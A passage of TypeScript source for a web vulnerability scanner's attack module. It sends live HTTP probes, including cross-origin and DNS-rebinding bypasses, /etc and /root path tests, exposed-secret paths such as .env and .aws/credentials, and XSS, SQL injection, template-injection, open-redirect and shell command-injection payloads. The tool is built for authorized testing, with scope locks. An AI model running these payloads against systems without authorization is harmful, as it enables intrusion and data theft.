/**
 * Layer 2 of phx's security workbench: the ATTACKER. It does not read the code; it sends real HTTP
 * requests to a RUNNING target and tries to break in, then shows the exact request and response as
 * proof. A probe never trusts the source: it tries the attack and reports what actually happened —
 * `vulnerable` (it got through), `blocked` (the target refused, shown so you see it was really tried),
 * or `inconclusive`. "Blocked" is evidence the defence held this time, never a clean bill of health.
 *
 * Two modes, decided by the network, not by a prompt (see repeater.ts for the scope lock):
 *   - local  — a loopback target is your own copy: every attack may run, destructive ones included.
 *   - prod   — any other host runs only when it is listed AND the scope is authorized (written
 *              authorization). There, an attack that writes or runs code needs `destructive` on top.
 *
 * Nothing here calls a model. The sender is injected so the engine stays testable; rawSender() below
 * speaks HTTP by hand so an attack can set Host, Origin and Sec-Fetch-* exactly as a real attacker
 * (or a DNS-rebinding page) would — fetch() forbids those headers, so it cannot test this guard.
 */
import { request as httpRequest } from "node:http";
import { request as httpsRequest } from "node:https";
import { connect as tcpConnect } from "node:net";
import { type Severity, maskSecret } from "./security.js";
import { type Scope, inScope, isLoopback, reflects } from "./repeater.js";
import { type Endpoint, crawl } from "./crawl.js";

export type { Severity };

/** What an attack costs if it works: read of data, a write to the target, or code running on it. */
export type Impact = "read" | "write" | "rce";
export type Verdict = "vulnerable" | "blocked" | "inconclusive" | "held";

/** One request sent and its answer: the proof a person can replay by hand. Bodies are masked and capped. */
export interface Exchange {
  method: string;
  path: string;
  reqHeaders: Record<string, string>;
  reqBody?: string;
  status: number;
  resHeaders: Record<string, string>;
  resBody: string;
  ms: number;
  /** The request never left (out of scope) or failed at the socket; `status` is 0 then. */
  error?: string;
}

export interface AttackFinding {
  probe: string;
  title: string;
  severity: Severity;
  verdict: Verdict;
  impact: Impact;
  cwe: string[];
  /** What the attack tries and what getting through would mean. */
  what: string;
  /** The engine's reading of THIS result, marked as interpretation, never fact. */
  reading: string;
  /** The requests that make the case, in order. */
  proof: Exchange[];
  /** Set when a vulnerable finding was re-run and still got in — confirmed, not a one-off fluke. */
  verified?: boolean;
}

export type Sender = (req: { method: string; path: string; headers?: Record<string, string>; body?: string }) => Promise<Exchange>;

export interface Target {
  /** Origin of the running target, e.g. http://127.0.0.1:3000. */
  base: string;
  /** The full URL the user gave, path and query included. Generic probes attack ITS endpoint and
   *  parameters — so pointing the attacker at https://site/search?q=hi tests that search's q. */
  url: string;
  scope: Scope;
  /** Allow attacks that write or run code. Loopback copies allow them anyway. */
  destructive?: boolean;
  /** Logged-in sessions to test access control with: each is a name and the headers that carry its
   *  session (Cookie, Authorization, …). With two or more, the attacker checks whether one account can
   *  reach another's data (IDOR/BOLA) and whether a signed-out visitor can. Empty = no access testing. */
  identities?: Identity[];
}

export interface Identity {
  /** A label for the account, e.g. "alice" or "admin". */
  name: string;
  /** The headers that make a request act as this account, e.g. { Cookie: "session=…" }. */
  headers: Record<string, string>;
}

export type Mode = "local" | "prod";
export const modeOf = (base: string): Mode => (isLoopback(new URL(base).hostname) ? "local" : "prod");

/**
 * May a probe of this impact run against this target? Loopback (your copy) allows everything. A prod
 * target must be authorized for anything, and authorized AND destructive to write or run code.
 */
export function attackAllowed(target: Target, impact: Impact): { ok: true } | { ok: false; reason: string } {
  if (modeOf(target.base) === "local") return { ok: true };
  if (!target.scope.authorized) return { ok: false, reason: "prod target without written authorization (scope not authorized)" };
  if (impact !== "read" && !target.destructive) return { ok: false, reason: `a ${impact} attack on a prod target needs the destructive opt-in` };
  return { ok: true };
}

const flatten = (h: Record<string, string | string[] | undefined>): Record<string, string> =>
  Object.fromEntries(Object.entries(h).map(([k, v]) => [k, Array.isArray(v) ? v.join(", ") : String(v ?? "")]));

const RES_CAP = 64 * 1024;

/** An HTTP client that honours the scope lock and lets a probe set ANY header, Host included. */
export function rawSender(target: Target, timeoutMs = 15000): Sender {
  return ({ method, path, headers = {}, body }) =>
    new Promise<Exchange>((resolve) => {
      const started = Date.now();
      const base: Exchange = { method, path, reqHeaders: headers, reqBody: body, status: 0, resHeaders: {}, resBody: "", ms: 0 };
      let url: URL;
      try {
        url = new URL(path, target.base);
      } catch {
        resolve({ ...base, error: "the path is not a valid URL" });
        return;
      }
      const check = inScope(url.href, target.scope);
      if (!check.ok) {
        resolve({ ...base, error: `out of scope: ${check.reason}` });
        return;
      }
      const mod = url.protocol === "https:" ? httpsRequest : httpRequest;
      const req = mod(url, { method, headers }, (res) => {
        const chunks: Buffer[] = [];
        let size = 0;
        res.on("data", (c: Buffer) => {
          if (size < RES_CAP) chunks.push(c);
          size += c.length;
        });
        res.on("end", () =>
          resolve({
            ...base,
            status: res.statusCode ?? 0,
            resHeaders: flatten(res.headers),
            resBody: Buffer.concat(chunks).toString("utf8").slice(0, RES_CAP),
            ms: Date.now() - started,
          }),
        );
      });
      req.on("error", (e) => resolve({ ...base, error: e.message, ms: Date.now() - started }));
      req.setTimeout(timeoutMs, () => req.destroy(new Error("timed out")));
      if (body) req.write(body);
      req.end();
    });
}

/** Hides secrets and private content in the proof before it is shown or synced. */
function clean(e: Exchange): Exchange {
  return { ...e, resBody: maskSecret(e.resBody).slice(0, 4000), reqBody: e.reqBody ? maskSecret(e.reqBody) : e.reqBody };
}

export interface ProbeOpts {
  /** Seconds a timing attack asks the target to sleep; small in tests. */
  sleepS: number;
  /** The attack surface the crawler mapped: every endpoint with a parameter a probe can attack. */
  endpoints: Endpoint[];
  /** The logged-in sessions to test access control with (see Target.identities). */
  identities: Identity[];
}

export interface Probe {
  id: string;
  label: string;
  impact: Impact;
  /** One line: what this probe attacks. */
  about: string;
  run(send: Sender, base: string, opts: ProbeOpts): Promise<AttackFinding[]>;
}

// ── Probes ────────────────────────────────────────────────────────────────────────────────────

/**
 * The local-only guard (refuse()): a site in the browser, or a DNS-rebinding page, must NOT be able to
 * reach the API. We hit a route that serves private data with a legit same-origin request first (to
 * show it answers), then with a cross-site origin, a spoofed Host (rebinding), and a null origin.
 */
const GUARD: Probe = {
  id: "guard-bypass",
  label: "Local-only guard (cross-site / DNS rebinding)",
  impact: "read",
  about: "can a web page or a rebinding host reach the API that has no login?",
  async run(send, origin) {
    const route = "/api/conversations"; // lists the user's conversations: private, behind refuse() only
    const legit = await send({ method: "GET", path: route, headers: { Origin: origin, "Sec-Fetch-Site": "same-origin" } });
    const attacks: { name: string; headers: Record<string, string> }[] = [
      { name: "cross-site origin", headers: { Origin: "http://evil.example", "Sec-Fetch-Site": "cross-site" } },
      { name: "spoofed Host (DNS rebinding)", headers: { Host: "evil.attacker.test" } },
      { name: "null origin (sandboxed iframe)", headers: { Origin: "null", "Sec-Fetch-Site": "cross-site" } },
      { name: "no browser headers (non-browser client)", headers: {} },
    ];
    const tried = await Promise.all(attacks.map(async (a) => ({ ...a, ex: await send({ method: "GET", path: route, headers: a.headers }) })));
    const cross = tried.filter((t) => t.name !== "no browser headers (non-browser client)");
    const got = cross.filter((t) => t.ex.status === 200);
    const legitOk = legit.status === 200;
    const vulnerable = legitOk && got.length > 0;
    return [
      {
        probe: this.id,
        title: "A web page could reach phx's API without a login",
        severity: "critical",
        verdict: !legitOk ? "inconclusive" : vulnerable ? "vulnerable" : "blocked",
        impact: "read",
        cwe: ["CWE-346", "CWE-350", "CWE-1385"],
        what: "phx has no login and runs commands; the only wall is refuse(), which must let in only this computer's own pages. If a cross-site request or a spoofed Host gets 200, any website you open could read your data and drive phx.",
        reading:
          !legitOk
            ? `The legit request did not get 200 (${legit.status}): maybe nothing is running there, or the route moved. Could not judge.`
            : vulnerable
              ? `Got in with: ${got.map((g) => g.name).join(", ")}. The guard let a cross-origin request through — treat as a real hole and confirm by hand.`
              : `Every bypass was refused (${cross.map((t) => `${t.name}: ${t.ex.status || t.ex.error}`).join("; ")}). The guard held this time. Not a guarantee for every route or method.`,
        proof: [legit, ...tried.map((t) => t.ex)].map(clean),
      },
    ];
  },
};

/**
 * The project routes take a `cwd`. They must stay inside the projects area. If an absolute path like
 * /etc or /root is accepted, the route is an existence oracle for any path and reads files from it.
 */
const CONFINE: Probe = {
  id: "path-confinement",
  label: "Folder confinement (cwd outside the project)",
  impact: "read",
  about: "does a cwd parameter let you point the server outside its project area?",
  async run(send, origin) {
    const outside = ["/etc", "/root", "/", "/home"];
    const tried = await Promise.all(
      outside.map((p) => send({ method: "GET", path: `/api/architecture?cwd=${encodeURIComponent(p)}`, headers: { Origin: origin, "Sec-Fetch-Site": "same-origin" } })),
    );
    const leaked = tried.filter((e) => e.status === 200 && /"dir"\s*:\s*"\/(etc|root|home)?"/.test(e.resBody));
    return [
      {
        probe: this.id,
        title: "A cwd parameter reaches folders outside the project",
        severity: leaked.length ? "high" : "info",
        verdict: leaked.length ? "vulnerable" : "blocked",
        impact: "read",
        cwe: ["CWE-22", "CWE-285"],
        what: "The project routes should only open folders under the projects area. Accepting an absolute path such as /etc or /root turns the route into a way to test which paths exist and to read files (docs/*.md) from any of them.",
        reading: leaked.length
          ? `Accepted: ${leaked.map((e) => e.path.split("cwd=")[1]).join(", ")}. The route confines nothing; confine it to the projects area and refuse anything outside.`
          : "No outside path was accepted. The confinement held for the paths tried.",
        proof: tried.map(clean),
      },
    ];
  },
};

const WANTED = [
  { h: "content-security-policy", why: "no CSP: nothing limits what scripts a page may load or where it may send data" },
  { h: "x-frame-options", why: "no X-Frame-Options and no CSP frame-ancestors: the page can be framed (clickjacking)", alt: (r: Record<string, string>) => /frame-ancestors/i.test(r["content-security-policy"] ?? "") },
  { h: "x-content-type-options", why: "no X-Content-Type-Options: the browser may sniff a response into another type" },
];

/** Missing response headers and a technology banner, read from the running server. */
const HEADERS: Probe = {
  id: "security-headers",
  label: "Response hardening (headers)",
  impact: "read",
  about: "does the running server send the headers that keep the page safe in a browser?",
  async run(send, origin) {
    const ex = await send({ method: "GET", path: "/", headers: { Origin: origin, "Sec-Fetch-Site": "same-origin" } });
    const r = ex.resHeaders;
    const missing = WANTED.filter((w) => !r[w.h] && !(w.alt?.(r) ?? false)).map((w) => w.why);
    const banner = r["x-powered-by"] ? `X-Powered-By reveals the stack: ${r["x-powered-by"]}.` : "";
    const notes = [...missing, banner].filter(Boolean);
    return [
      {
        probe: this.id,
        title: "The page is served without some hardening headers",
        severity: missing.length ? "low" : "info",
        verdict: notes.length ? "vulnerable" : "blocked",
        impact: "read",
        cwe: ["CWE-693", "CWE-200"],
        what: "A page with no CSP, framing or sniffing protection is easier to abuse once an attacker has any foothold in the browser. On a localhost-only app the risk is lower, but these are cheap to add and matter the day phx is exposed.",
        reading: notes.length ? notes.join(" ") : "The headers checked are all present.",
        proof: [clean(ex)],
      },
    ];
  },
};

/**
 * Command execution (RCE) by TIME. Every place that takes a free value — cwd, q, name — is appended with
 * a payload that, IF it reaches a shell, makes the target sleep. We measure: a payload that runs adds the
 * sleep to the response time; one that is treated as plain text does not. Confirmed twice before it counts.
 * sleep changes nothing on the target, so this is safe to run, but it proves the target CAN run a command
 * — so its impact is `rce`: on a prod target it needs authorization and the destructive opt-in.
 */
interface Point {
  where: string;
  /** A value the route accepts and that reaches the vulnerable code (an existing dir for cwd, any text for q). */
  base: string;
  build(value: string): { method: string; path: string; headers?: Record<string, string>; body?: string };
}

const SAME = (origin: string) => ({ Origin: origin, "Sec-Fetch-Site": "same-origin" });
const JSONH = (origin: string) => ({ ...SAME(origin), "content-type": "application/json" });

/** How a shell would be reached, if the value were not escaped. The sleep marker {s} is filled in. */
const PAYLOADS = ["{b}; sleep {s}", "{b} | sleep {s}", "{b}$(sleep {s})", "{b}`sleep {s}`", "{b}%0asleep {s}", "{b}& sleep {s} &"];

function points(origin: string): Point[] {
  const q = JSONH(origin);
  const g = SAME(origin);
  return [
    { where: "POST /api/security/audit (cwd)", base: "/", build: (v) => ({ method: "POST", path: "/api/security/audit", headers: q, body: JSON.stringify({ cwd: v }) }) },
    { where: "GET /api/architecture (cwd)", base: "/", build: (v) => ({ method: "GET", path: `/api/architecture?cwd=${encodeURIComponent(v)}`, headers: g }) },
    { where: "GET /api/phx/files (q)", base: "x", build: (v) => ({ method: "GET", path: `/api/phx/files?q=${encodeURIComponent(v)}`, headers: g }) },
    { where: "GET /api/library/search (q)", base: "test", build: (v) => ({ method: "GET", path: `/api/library/search?q=${encodeURIComponent(v)}`, headers: g }) },
    { where: "GET /api/conversations (q)", base: "test", build: (v) => ({ method: "GET", path: `/api/conversations?q=${encodeURIComponent(v)}`, headers: g }) },
  ];
}

const CMDI: Probe = {
  id: "command-injection",
  label: "Command execution through a parameter (timing)",
  impact: "rce",
  about: "does any free value (cwd, q, name) reach a shell, so a command runs on the target?",
  async run(send, origin, { sleepS }) {
    const need = sleepS * 1000 * 0.8; // a real run adds about the whole sleep; allow for jitter
    const proof: Exchange[] = [];
    let hit: { where: string } | undefined;
    for (const pt of points(origin)) {
      const b1 = await send(pt.build(pt.base));
      const b2 = await send(pt.build(pt.base));
      const baseMs = Math.min(b1.ms, b2.ms);
      for (const tpl of PAYLOADS) {
        const mk = () => pt.build(tpl.replace("{b}", pt.base).replaceAll("{s}", String(sleepS)));
        const first = await send(mk());
        if (first.status === 0 || first.ms < baseMs + need) continue;
        const second = await send(mk()); // confirm: a one-off slow answer is not a command
        if (second.ms >= baseMs + need) {
          hit = { where: pt.where };
          proof.push(b1, first, second);
          break;
        }
      }
      if (hit) break;
    }
    return [
      {
        probe: this.id,
        title: hit ? `A parameter runs a shell command on the target (${hit.where})` : "No parameter was made to run a command",
        severity: hit ? "critical" : "info",
        verdict: hit ? "vulnerable" : "blocked",
        impact: "rce",
        cwe: ["CWE-77", "CWE-78"],
        what: "phx runs commands and has no login. If a value from a request reaches a shell, an attacker who can call the API runs any program on the machine. The payload only asks the target to sleep; a measured delay means the command ran.",
        reading: hit
          ? `The payload added about ${sleepS}s to the answer, twice, at ${hit.where}. The value reached a command — treat as a real RCE and confirm by replaying with a longer sleep.`
          : `No payload delayed any answer. The values tried are passed as arguments, not through a shell, as far as these attacks reach. Not a proof that no command path exists.`,
        proof: proof.length ? proof.map(clean) : [],
      },
    ];
  },
};

// ── Generic probes ──────────────────────────────────────────────────────────────────────────────
// These attack the TARGET's own endpoint and parameters (from the URL you give), so they work on any
// site, not just phx. Pointing the attacker at https://site/search?q=hi makes them test that q.

/** Every parameter of an endpoint a probe can attack — query and form body together. */
function params(ep: Endpoint): string[] {
  return [...Object.keys(ep.query), ...(ep.body ? Object.keys(ep.body) : [])];
}

/** The value the endpoint already carries for a parameter, to send as the honest baseline. */
function baseValue(ep: Endpoint, name: string): string {
  return ep.query[name] ?? ep.body?.[name] ?? "";
}

/** A short, human label for where a parameter lives, e.g. "q in GET /search". */
const at = (ep: Endpoint, name: string): string => `${name} in ${ep.method} ${ep.path}`;

/**
 * Build the request that sets ONE parameter to a payload and keeps the rest — the heart of attacking the
 * whole surface. A query parameter is rewritten in the URL; a form field, in the POST body; GET or POST is
 * taken from the endpoint, so the same probe hits a search box and a login form alike.
 */
function inject(ep: Endpoint, name: string, value: string, origin: string): { method: string; path: string; headers: Record<string, string>; body?: string } {
  const query = { ...ep.query };
  const body = ep.body ? { ...ep.body } : undefined;
  if (name in query) query[name] = value;
  else if (body && name in body) body[name] = value;
  const qs = new URLSearchParams(query).toString();
  const path = ep.path + (qs ? `?${qs}` : "");
  if (ep.method === "POST") {
    return { method: "POST", path, headers: { ...SAME(origin), "content-type": "application/x-www-form-urlencoded" }, body: new URLSearchParams(body ?? {}).toString() };
  }
  return { method: "GET", path, headers: SAME(origin) };
}

/** Every (endpoint, parameter) pair across the surface — what a parameter probe walks. */
function points2(endpoints: Endpoint[]): { ep: Endpoint; name: string }[] {
  return endpoints.flatMap((ep) => params(ep).map((name) => ({ ep, name })));
}

const noPoints = (probe: Probe, impact: Impact, cwe: string[]): AttackFinding => ({
  probe: probe.id,
  title: `${probe.label}: nothing to test`,
  severity: "info",
  verdict: "inconclusive",
  impact,
  cwe,
  what: probe.about,
  reading: "The crawler found no endpoint with a parameter to attack. Give a URL with parameters, or a site the spider can walk (links and forms), so there is a surface to test.",
  proof: [],
});

const looksHtml = (ex: Exchange): boolean => /text\/html/i.test(ex.resHeaders["content-type"] ?? "") || /<html|<!doctype/i.test(ex.resBody);

/**
 * Files that should never be reachable over HTTP. We ask for each and only call it a find when the body
 * actually looks like that file — a 200 with the right shape, not any 200. An exposed .env or .git is a
 * hand to the attacker, so a find is serious.
 */
const EXPOSED: { path: string; sig: RegExp; why: string }[] = [
  { path: "/.env", sig: /(^|\n)\s*[A-Z][A-Z0-9_]*\s*=/, why: "an .env file with variables" },
  { path: "/.env.local", sig: /(^|\n)\s*[A-Z][A-Z0-9_]*\s*=/, why: "an .env.local file" },
  { path: "/.git/HEAD", sig: /ref:\s*refs\//, why: "a .git repository (HEAD is readable)" },
  { path: "/.git/config", sig: /\[core\]|\[remote /, why: "the .git config" },
  { path: "/.svn/entries", sig: /(^|\n)(dir|\d+)\b/, why: "a .svn checkout" },
  { path: "/.aws/credentials", sig: /aws_access_key_id/i, why: "AWS credentials" },
  { path: "/config.json", sig: /["'](password|secret|token|api[_-]?key)["']\s*:/i, why: "a config.json carrying secrets" },
  { path: "/.htpasswd", sig: /:\$(apr1|2[aby]|1|6)\$/, why: "an .htpasswd with password hashes" },
  { path: "/server-status", sig: /Apache Server Status|Server Version:/i, why: "Apache server-status" },
  { path: "/actuator/env", sig: /"(propertySources|activeProfiles)"/, why: "a Spring Actuator env dump" },
  { path: "/phpinfo.php", sig: /phpinfo\(\)|<title>PHP Version/i, why: "a phpinfo() page" },
  { path: "/swagger.json", sig: /"(swagger|openapi)"\s*:/i, why: "an API spec (swagger/openapi)" },
  { path: "/.DS_Store", sig: /Bud1/, why: "a .DS_Store that lists filenames" },
];

const SENSITIVE: Probe = {
  id: "exposed-files",
  label: "Secret and internal files reachable over HTTP",
  impact: "read",
  about: "is a .env, .git, backup, config or status page served to anyone who asks?",
  async run(send, base) {
    const found: { why: string; ex: Exchange }[] = [];
    const tried: Exchange[] = [];
    for (const f of EXPOSED) {
      const ex = await send({ method: "GET", path: f.path, headers: SAME(base) });
      tried.push(ex);
      if (ex.status === 200 && f.sig.test(ex.resBody)) found.push({ why: f.why, ex });
    }
    return [
      {
        probe: this.id,
        title: found.length ? `Internal files are served over HTTP (${found.length})` : "No internal file was reachable",
        severity: found.length ? "high" : "info",
        verdict: found.length ? "vulnerable" : "blocked",
        impact: "read",
        cwe: ["CWE-200", "CWE-538", "CWE-540"],
        what: "A web server should never hand out its source control, environment file, backups or status pages. Any of these can leak secrets, credentials or the whole codebase to anyone who knows the path.",
        reading: found.length
          ? `Reachable: ${found.map((f) => f.why).join("; ")}. Open each and rotate anything it exposes.`
          : "None of the files checked were served (404 or the body did not match). Only the paths in this list were tried.",
        proof: (found.length ? found.map((f) => f.ex) : tried.filter((e) => e.status === 200).slice(0, 2)).map(clean),
      },
    ];
  },
};

const XSS_MARK = 'phx7z"><svg/onload=alert(1)>';

/**
 * Reflected XSS: a parameter whose value comes straight back inside the HTML lets an attacker run script
 * in a victim's browser. We send a marked payload and read the response: returned raw in HTML is a hit;
 * returned escaped is the defence working; not returned at all tells us nothing about this parameter.
 */
const XSS: Probe = {
  id: "reflected-xss",
  label: "Reflected cross-site scripting (XSS)",
  impact: "read",
  about: "does a parameter come back unescaped inside the HTML, so a page can run attacker script?",
  async run(send, base, { endpoints }) {
    const pts = points2(endpoints);
    if (!pts.length) return [noPoints(this, "read", ["CWE-79"])];
    let raw: { where: string; ex: Exchange } | undefined;
    let escaped: { where: string; ex: Exchange } | undefined;
    for (const { ep, name } of pts) {
      const ex = await send(inject(ep, name, XSS_MARK, base));
      const r = reflects(XSS_MARK, ex.resBody);
      if (r.rawReflected && looksHtml(ex)) raw ??= { where: at(ep, name), ex };
      else if (r.escapedReflected || r.rawReflected) escaped ??= { where: at(ep, name), ex };
      if (raw) break;
    }
    const hit = raw;
    const show = raw ?? escaped;
    return [
      {
        probe: this.id,
        title: hit ? `A parameter is reflected unescaped into the HTML (${hit.where})` : "No parameter reflected the payload unescaped",
        severity: hit ? "high" : "info",
        verdict: hit ? "vulnerable" : escaped ? "blocked" : "inconclusive",
        impact: "read",
        cwe: ["CWE-79"],
        what: "If a value is written into the page without escaping, an attacker sends a victim a link (or a form post) that runs script in their session — stealing cookies, acting as them, defacing the page.",
        reading: hit
          ? `The payload came back raw inside HTML through ${hit.where}. A crafted request runs script in a visitor's browser. Confirm by opening the proof and watching it execute.`
          : escaped
            ? `The payload was reflected but HTML-escaped through ${escaped.where}, so it did not execute. The escaping held this time.`
            : `The payload was not reflected by any of the ${pts.length} parameter(s) tested across the surface. Not a proof there is no XSS elsewhere (stored or DOM-based is not covered here).`,
        proof: show ? [clean(show.ex)] : [],
      },
    ];
  },
};

const REDIRECT_EVIL = "https://phx-attack.example/pwned";
const REDIRECT_HINT = /^(next|url|uri|redirect|redirect_uri|redirecturl|return|returnurl|return_to|dest|destination|to|continue|goto|target|callback|forward|out|link)$/i;

/**
 * Open redirect: a parameter that sends the browser to any URL the attacker names. Used to make a phishing
 * link look like it starts on the trusted site, and to bounce through OAuth. We ask the target to redirect
 * to an outside host (the client does NOT follow) and read the Location it answers with.
 */
const REDIRECT: Probe = {
  id: "open-redirect",
  label: "Open redirect",
  impact: "read",
  about: "will a parameter make the target redirect the browser to any outside URL?",
  async run(send, base, { endpoints }) {
    const pts = points2(endpoints);
    if (!pts.length) return [noPoints(this, "read", ["CWE-601"])];
    const order = [...pts].sort((a, b) => Number(REDIRECT_HINT.test(b.name)) - Number(REDIRECT_HINT.test(a.name)));
    let hit: { where: string; ex: Exchange; loc: string } | undefined;
    let any3xx: Exchange | undefined;
    for (const { ep, name } of order) {
      const ex = await send(inject(ep, name, REDIRECT_EVIL, base));
      const loc = ex.resHeaders["location"] ?? "";
      if (ex.status >= 300 && ex.status < 400) {
        any3xx ??= ex;
        if (loc.startsWith(REDIRECT_EVIL) || /^https?:\/\/(www\.)?phx-attack\.example/i.test(loc)) {
          hit = { where: at(ep, name), ex, loc };
          break;
        }
      }
    }
    return [
      {
        probe: this.id,
        title: hit ? `A parameter redirects the browser to any URL (${hit.where})` : "No parameter opened a redirect off-site",
        severity: hit ? "medium" : "info",
        verdict: hit ? "vulnerable" : "blocked",
        impact: "read",
        cwe: ["CWE-601"],
        what: "A redirect that trusts a parameter lets an attacker craft a link that starts on your domain and lands on theirs — ideal for phishing and for stealing OAuth codes.",
        reading: hit
          ? `${hit.where} sent the browser to ${hit.loc} (an outside host). An attacker picks the destination. Allow only a known list of paths.`
          : any3xx
            ? "The target redirected, but kept the destination on its own site — the external URL was not honoured."
            : `No parameter produced an off-site redirect across the ${pts.length} tested.`,
        proof: hit ? [clean(hit.ex)] : any3xx ? [clean(any3xx)] : [],
      },
    ];
  },
};

const SQL_ERR = /(SQL syntax|SQLSTATE\[|ORA-\d{5}|psql:|PG::\w+Error|pg_query|mysql_fetch|mysqli?_|SQLiteException|SQLite3::|unterminated quoted string|syntax error at or near|Microsoft OLE DB|ODBC SQL Server|Unclosed quotation mark|quoted string not properly terminated|You have an error in your SQL)/i;

/**
 * SQL injection, the loud kind: a single quote that breaks a query makes the database error show up in the
 * response. We send a baseline, then the same value with a quote, and only flag it when a database error
 * appears that the baseline did not have. It is a strong lead; confirm by extracting data on a copy.
 */
const SQLI: Probe = {
  id: "sqli-error",
  label: "SQL injection (database error)",
  impact: "read",
  about: "does a quote in a parameter make a database error surface in the response?",
  async run(send, base, { endpoints }) {
    const pts = points2(endpoints);
    if (!pts.length) return [noPoints(this, "read", ["CWE-89"])];
    let hit: { where: string; before: Exchange; after: Exchange } | undefined;
    for (const { ep, name } of pts) {
      const v = baseValue(ep, name);
      const before = await send(inject(ep, name, v, base));
      const after = await send(inject(ep, name, `${v}'`, base));
      if (SQL_ERR.test(after.resBody) && !SQL_ERR.test(before.resBody)) {
        hit = { where: at(ep, name), before, after };
        break;
      }
    }
    return [
      {
        probe: this.id,
        title: hit ? `A quote in a parameter triggers a database error (${hit.where})` : "No parameter surfaced a database error",
        severity: hit ? "critical" : "info",
        verdict: hit ? "vulnerable" : "blocked",
        impact: "read",
        cwe: ["CWE-89"],
        what: "If a parameter is pasted into a SQL query, an attacker reads or changes the whole database. A database error appearing when you add a quote is the classic tell that the value reaches the query unescaped.",
        reading: hit
          ? `Adding a quote to ${hit.where} produced a database error the clean request did not. The value reaches the query. Confirm with a boolean or UNION test on a copy — do not extract from production.`
          : `No parameter produced a database error on a quote, across the ${pts.length} tested. This only catches error-based injection; blind injection is covered by its own probe.`,
        proof: hit ? [clean(hit.before), clean(hit.after)] : [],
      },
    ];
  },
};

// ── More injection classes, all walking the surface the same way ────────────────────────────────

/**
 * Blind SQL injection by TIME. When a quote shows no error, injection can still be there, silent. We ask
 * the database to sleep only when our condition is true and measure: a payload that runs adds the sleep;
 * one treated as text does not. Confirmed twice, like the command-injection probe, before it counts.
 */
const SQLI_BLIND: Probe = {
  id: "sqli-blind",
  label: "Blind SQL injection (time-based)",
  impact: "read",
  about: "does a parameter delay the answer when asked to, proving a query runs even with no error shown?",
  async run(send, base, { endpoints, sleepS }) {
    const pts = points2(endpoints);
    if (!pts.length) return [noPoints(this, "read", ["CWE-89"])];
    const need = sleepS * 1000 * 0.8;
    const tpl = (v: string) => [`${v}' AND SLEEP(${sleepS})-- -`, `${v}'||pg_sleep(${sleepS})||'`, `${v}' AND ${sleepS}=SLEEP(${sleepS})-- -`, `${v}");SELECT SLEEP(${sleepS})-- -`];
    let hit: { where: string; proof: Exchange[] } | undefined;
    for (const { ep, name } of pts) {
      const v = baseValue(ep, name);
      const b1 = await send(inject(ep, name, v, base));
      const b2 = await send(inject(ep, name, v, base));
      const baseMs = Math.min(b1.ms, b2.ms);
      for (const payload of tpl(v)) {
        const first = await send(inject(ep, name, payload, base));
        if (first.status === 0 || first.ms < baseMs + need) continue;
        const second = await send(inject(ep, name, payload, base));
        if (second.ms >= baseMs + need) {
          hit = { where: at(ep, name), proof: [b1, first, second] };
          break;
        }
      }
      if (hit) break;
    }
    return [
      {
        probe: this.id,
        title: hit ? `A parameter delays the query on command — blind SQL injection (${hit.where})` : "No parameter showed a timed delay",
        severity: hit ? "critical" : "info",
        verdict: hit ? "vulnerable" : "blocked",
        impact: "read",
        cwe: ["CWE-89"],
        what: "Blind SQL injection reads the database one yes/no question at a time, with no error ever shown — a sleep that only fires on a true condition is the proof the query is under the attacker's control.",
        reading: hit
          ? `${hit.where} added about ${sleepS}s to the answer on command, twice. The query runs attacker SQL. Confirm by extracting a single known value on a copy.`
          : `No parameter delayed the answer across the ${pts.length} tested. Not a proof there is no blind injection with a different syntax.`,
        proof: hit ? hit.proof.map(clean) : [],
      },
    ];
  },
};

const SSTI_PROBE = "${{<%[%'\"}}%\\"; // breaks naive template concatenation
const SSTI_MATH = { send: "phx{{7*7}}phx", hit: "phx49phx" }; // 49 only if the template engine evaluated it

/**
 * Server-side template injection: a value dropped into a template (Jinja, Twig, Freemarker, Handlebars…)
 * that is then rendered can run code on the server. We send a tiny arithmetic expression; if "7*7" comes
 * back as "49", the engine evaluated our input — a direct line to remote code execution.
 */
const SSTI: Probe = {
  id: "ssti",
  label: "Server-side template injection (SSTI)",
  impact: "read",
  about: "does a parameter get evaluated by a template engine, so {{7*7}} comes back as 49?",
  async run(send, base, { endpoints }) {
    const pts = points2(endpoints);
    if (!pts.length) return [noPoints(this, "read", ["CWE-1336", "CWE-94"])];
    let hit: { where: string; ex: Exchange } | undefined;
    for (const { ep, name } of pts) {
      const ex = await send(inject(ep, name, SSTI_MATH.send, base));
      if (ex.resBody.includes(SSTI_MATH.hit)) {
        hit = { where: at(ep, name), ex };
        break;
      }
    }
    return [
      {
        probe: this.id,
        title: hit ? `A parameter is evaluated by a template engine (${hit.where})` : "No parameter evaluated a template expression",
        severity: hit ? "critical" : "info",
        verdict: hit ? "vulnerable" : "blocked",
        impact: "read",
        cwe: ["CWE-1336", "CWE-94"],
        what: "When user input lands inside a server-side template that is then rendered, an attacker's expression runs on the server — usually a short step from reading files and running commands.",
        reading: hit
          ? `${hit.where} turned {{7*7}} into 49: the engine evaluated our input. Escalate carefully on a copy — this is typically RCE.`
          : `No parameter evaluated the expression across the ${pts.length} tested.`,
        proof: hit ? [clean(hit.ex)] : [],
      },
    ];
  },
};

/**
 * Command execution (RCE) by TIME, on the crawled surface: every discovered parameter is appended with a
 * payload that sleeps if it reaches a shell. Same measure-and-confirm as the phx-specific probe, but aimed
 * at any site's own parameters.
 */
const CMDI_PARAM: Probe = {
  id: "command-injection",
  label: "Command execution through a parameter (timing)",
  impact: "rce",
  about: "does any parameter reach a shell, so a command runs on the target?",
  async run(send, base, { endpoints, sleepS }) {
    const pts = points2(endpoints);
    if (!pts.length) return [noPoints(this, "rce", ["CWE-77", "CWE-78"])];
    const need = sleepS * 1000 * 0.8;
    let hit: { where: string; proof: Exchange[] } | undefined;
    for (const { ep, name } of pts) {
      const v = baseValue(ep, name);
      const b1 = await send(inject(ep, name, v, base));
      const b2 = await send(inject(ep, name, v, base));
      const baseMs = Math.min(b1.ms, b2.ms);
      for (const t of PAYLOADS) {
        const payload = t.replace("{b}", v).replaceAll("{s}", String(sleepS));
        const first = await send(inject(ep, name, payload, base));
        if (first.status === 0 || first.ms < baseMs + need) continue;
        const second = await send(inject(ep, name, payload, base));
        if (second.ms >= baseMs + need) {
          hit = { where: at(ep, name), proof: [b1, first, second] };
          break;
        }
      }
      if (hit) break;
    }
    return [
      {
        probe: this.id,
        title: hit ? `A parameter runs a shell command on the target (${hit.where})` : "No parameter was made to run a command",
        severity: hit ? "critical" : "info",
        verdict: hit ? "vulnerable" : "blocked",
        impact: "rce",
        cwe: ["CWE-77", "CWE-78"],
